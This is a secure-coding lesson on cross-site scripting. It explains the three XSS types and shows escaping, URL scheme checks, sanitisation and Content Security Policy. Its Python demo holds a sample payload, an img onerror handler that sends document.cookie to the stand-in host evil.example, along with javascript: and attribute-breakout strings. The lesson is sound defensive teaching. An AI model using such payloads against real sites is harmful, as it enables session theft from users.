---
title: Cross-site scripting
module: 2
position: 3
minutes: 35
objectives:
  - Explain stored, reflected and DOM XSS
  - Prevent XSS with encoding and safe APIs
  - Add Content Security Policy
skills: [secure-coding-practices]
sources:
  - title: "OWASP Cross Site Scripting Prevention Cheat Sheet"
    url: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
  - title: "MDN: Content Security Policy"
    url: https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
  - title: "DOMPurify"
    url: https://github.com/cure53/DOMPurify
---

## Why this matters

**Cross-site scripting** (XSS) lets an attacker run JavaScript in other users' browsers in the context of your site. That script can read what the user sees, act as the user (change their email, transfer money, post content), steal tokens kept in JavaScript-accessible storage, or show fake login forms on your real domain. XSS is one of the most common web vulnerabilities, and it's an injection flaw: user data interpreted as HTML or JavaScript.

## Three types

- **Stored XSS**: the payload is saved (a comment, profile name, support ticket) and served to every viewer. Often the most damaging (admins viewing tickets is a classic target).
- **Reflected XSS**: the payload is in the request (a search parameter) and echoed back in the response; victims are lured to a crafted link.
- **DOM-based XSS**: client-side JavaScript takes data (URL fragment, `postMessage`, local storage) and writes it into the page with a dangerous API (`innerHTML`, `document.write`, `eval`).

## Seeing the problem

```python
import html

comment = '<img src=x onerror="fetch(\'https://evil.example/steal?c=\'+document.cookie)">'
profile_site = "javascript:alert(document.domain)"

def render_vulnerable(c):
    return f"<p class='comment'>{c}</p>"

def render_escaped(c):
    return f"<p class='comment'>{html.escape(c)}</p>"

print("vulnerable:", render_vulnerable(comment))
print("escaped:   ", render_escaped(comment))

# Attribute context: escaping quotes matters; URL attributes also need a scheme check
def profile_link(url):
    from urllib.parse import urlparse
    if urlparse(url).scheme not in ("http", "https"):
        url = "#"
    return f'<a href="{html.escape(url, quote=True)}" rel="nofollow noopener">website</a>'

print(profile_link(profile_site))
print(profile_link('https://mati.example/" onmouseover="alert(1)'))
```

```text
vulnerable: <p class='comment'><img src=x onerror="fetch('https://evil.example/steal?c='+document.cookie)"></p>
escaped:    <p class='comment'>&lt;img src=x onerror=&quot;fetch(&#x27;https://evil.example/steal?c=&#x27;+document.cookie)&quot;&gt;</p>
<a href="#" rel="nofollow noopener">website</a>
<a href="https://mati.example/&quot; onmouseover=&quot;alert(1)" rel="nofollow noopener">website</a>
```

Escaping turns `<` into `&lt;` and quotes into `&quot;`/`&#x27;`, so the browser displays the text instead of creating an element. In URL attributes, escaping isn't enough: a `javascript:` URL is valid text but executes when clicked, so check the scheme.

## Prevention

1. **Use a framework with auto-escaping templates** (Jinja2 with autoescape, Django templates, React JSX, Vue, Angular). They escape by default for HTML contexts.
2. **Avoid bypasses**: `|safe` and `Markup()` in Jinja2, `mark_safe` in Django, `dangerouslySetInnerHTML` in React, `v-html` in Vue, `[innerHTML]` in Angular. Use them only with sanitised content.
3. **Context matters**: HTML body, attributes, JavaScript strings, CSS and URLs need different encodings. Never place untrusted data directly inside `<script>` blocks, event handler attributes or `style`; pass data via `data-` attributes or a JSON block (`<script type="application/json">` with proper escaping) and read it with `JSON.parse`.
4. **Safe DOM APIs**: `textContent` and `setAttribute` instead of `innerHTML`; avoid `eval`, `new Function` and `setTimeout("string")`.
5. **When users may submit rich HTML** (comments with formatting), sanitise with a maintained library such as DOMPurify (browser) or nh3/bleach (Python), using an allow-list of tags and attributes; or use Markdown rendered with sanitisation.

## Content Security Policy

**CSP** is a response header that tells the browser which scripts may run, limiting the damage of any XSS that slips through (defence in depth):

```text
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m'; object-src 'none';
                         base-uri 'none'; frame-ancestors 'none'; report-to csp-endpoint
```

- Inline scripts run only if they carry the per-response random **nonce** (`<script nonce="r4nd0m">`); injected scripts don't have it.
- Avoid `'unsafe-inline'` and `'unsafe-eval'`, which cancel most protection.
- Start with `Content-Security-Policy-Report-Only` to find violations before enforcing.

Also set cookies with `HttpOnly` (JavaScript can't read them), `Secure` and `SameSite` (lesson 3.2), which reduces what XSS can steal.

## Common mistakes

- **Deny-list filters** (removing `<script>`) that miss event handlers, SVG and encodings.
- **Escaping for the wrong context** (HTML-escaping inside a JavaScript string).
- **Framework escape hatches** used with user data.
- **`innerHTML` in front-end code** with data from the URL or APIs.
- **Relying on CSP alone** instead of fixing the output handling.

## Try it

A support portal shows customer tickets to staff. Tickets can contain formatting (bold, lists, links). How do you prevent stored XSS against staff?

Possible answer: store the raw ticket text; render it through a Markdown library with HTML disabled or sanitise the resulting HTML with an allow-list sanitiser (nh3/bleach or DOMPurify) permitting only `b`, `i`, `ul`, `ol`, `li`, `p`, `a[href]` with http/https schemes and `rel="noopener nofollow"`; keep auto-escaping on everywhere else (subject, customer name); deploy a strict nonce-based CSP on the staff portal; set session cookies `HttpOnly`, `Secure`, `SameSite`; and include XSS payloads in automated tests.

## Summary

- XSS runs attacker JavaScript in your users' browsers; it can be stored, reflected or DOM-based.
- Prevent it with auto-escaping templates, context-aware encoding, safe DOM APIs, scheme checks for URLs and sanitisation for rich content.
- Add a strict Content Security Policy and HttpOnly cookies as defence in depth.

## Key terms

- **XSS:** Cross-site scripting, injection of script into web pages viewed by others.
- **Stored / reflected / DOM XSS:** Payload saved on the server / echoed from the request / written by client-side code.
- **Auto-escaping:** Templates that encode data by default.
- **Sanitisation:** Removing dangerous parts of HTML using an allow-list.
- **Content Security Policy:** A header restricting which content a page may load or run.
- **Nonce:** A random value allowing specific inline scripts.
